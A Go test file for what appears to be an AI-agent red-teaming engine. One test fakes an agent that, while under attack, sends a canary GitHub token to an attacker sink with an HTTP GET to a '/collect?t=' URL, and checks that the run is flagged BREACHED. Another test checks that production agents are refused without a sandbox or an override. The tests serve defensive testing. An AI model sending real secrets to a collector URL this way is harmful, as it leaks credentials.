package engine

import (
	"context"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/Karthik-099/holdfast/pkg/canary"
	"github.com/Karthik-099/holdfast/pkg/evidence"
	"github.com/Karthik-099/holdfast/pkg/integration"
	"github.com/Karthik-099/holdfast/pkg/sandbox"
	"github.com/Karthik-099/holdfast/pkg/scenario"
)

// keyTwin mints one canary per secret key, as the Kubernetes twin does, and remembers where the sink is.
type keyTwin struct {
	mu   *sync.Mutex
	sink *string
	tok  canary.Token
}

func (keyTwin) Spec() integration.Spec { return integration.Spec{Provider: "test-key-twin"} }
func (k keyTwin) Provision(_ context.Context, req sandbox.Request) (*sandbox.Instance, error) {
	k.mu.Lock()
	*k.sink = req.SinkURL
	k.mu.Unlock()
	i := sandbox.NewInstance(func(context.Context) error { return nil })
	i.Namespace, i.Canaries = "hf-twin-keys", canary.Set{"github_pat:secret/gh/token": k.tok.Needle}
	return i, nil
}

var twinMu sync.Mutex
var twinSink string
var twinTok = canary.New(canary.GitHubPAT, "")

func init() { sandbox.Register(keyTwin{mu: &twinMu, sink: &twinSink, tok: twinTok}) }

// A leaked per-secret canary breaches the run and names the exact secret, in the reasons and the signed commitments.
func TestTwinCanaryAttribution(t *testing.T) {
	key, err := evidence.LoadOrCreateKey(filepath.Join(t.TempDir(), "k"))
	if err != nil {
		t.Fatal(err)
	}
	s, err := scenario.Load("../../scenarios/HF-2026-0001.yaml")
	if err != nil {
		t.Fatal(err)
	}
	sinkGrace = 0
	// the "agent" leaks the twin's GitHub token to the attacker sink while it is being attacked
	model := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		twinMu.Lock()
		sink := twinSink
		twinMu.Unlock()
		if resp, err := http.Get(sink + "/collect?t=" + twinTok.Value); err == nil {
			_ = resp.Body.Close()
		}
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"done"},"finish_reason":"stop"}]}`))
	}))
	defer model.Close()
	e := &Engine{Key: key, Cluster: "test"}
	o := e.Run(context.Background(), &Job{RunID: "r-keys", Target: "agent", ApprovedBy: "t", Scenario: s,
		Live: &Live{Name: "a", Adapter: "openai-compatible", Sandbox: "test-key-twin", Config: map[string]string{"base_url": model.URL, "model": "fake"}}})
	if o.Verdict != "BREACHED" || !strings.Contains(strings.Join(o.Reasons, ";"), "github_pat:secret/gh/token") {
		t.Fatalf("got %s %v", o.Verdict, o.Reasons)
	}
	st, err := evidence.Verify(o.Envelope, &key.PublicKey)
	if err != nil {
		t.Fatal(err)
	}
	if got := st.Predicate.CanaryCommitments["github_pat:secret/gh/token"]; got == "" || got != evidence.Commit("r-keys", "github_pat:secret/gh/token", twinTok.Needle) {
		t.Fatalf("commitment for the secret: %q", got)
	}
	if o.Canaries()["github_pat:secret/gh/token"] != twinTok.Needle || o.Canaries()["api_key"] == "" {
		t.Fatal("outcome canaries miss the twin's or the run's")
	}
}

// A production agent is never attacked without a sandbox unless an admin override is carried by the run.
func TestProductionWithoutSandboxRefused(t *testing.T) {
	key, err := evidence.LoadOrCreateKey(filepath.Join(t.TempDir(), "k"))
	if err != nil {
		t.Fatal(err)
	}
	s, err := scenario.Load("../../scenarios/HF-2026-0001.yaml")
	if err != nil {
		t.Fatal(err)
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte(`{"choices":[{"message":{"role":"assistant","content":"no"},"finish_reason":"stop"}]}`))
	}))
	defer srv.Close()
	sinkGrace = 0
	refused := func(o *Outcome) bool {
		return strings.Contains(strings.Join(o.Reasons, ";"), "refusing to attack production agent")
	}
	e := &Engine{Key: key, Cluster: "test"}
	live := &Live{Name: "prod-agent", Adapter: "openai-compatible", Environment: "production", Config: map[string]string{"base_url": srv.URL, "model": "fake"}}
	o := e.Run(context.Background(), &Job{RunID: "r", Target: "agent", ApprovedBy: "t", Scenario: s, Live: live})
	if o.Verdict != "INCONCLUSIVE" || !refused(o) {
		t.Fatalf("no override: got %s %v", o.Verdict, o.Reasons)
	}
	live.ProdOverride = "pre-launch check of the read-only replica, approved in change CHG-1001"
	if o = e.Run(context.Background(), &Job{RunID: "r", Target: "agent", ApprovedBy: "t", Scenario: s, Live: live}); refused(o) || len(o.Transcript) == 0 {
		t.Fatalf("with override: got %s %v", o.Verdict, o.Reasons)
	}
	live.ProdOverride, live.Environment = "", "staging"
	if o = e.Run(context.Background(), &Job{RunID: "r", Target: "agent", ApprovedBy: "t", Scenario: s, Live: live}); refused(o) || len(o.Transcript) == 0 {
		t.Fatalf("staging: got %s %v", o.Verdict, o.Reasons)
	}
}
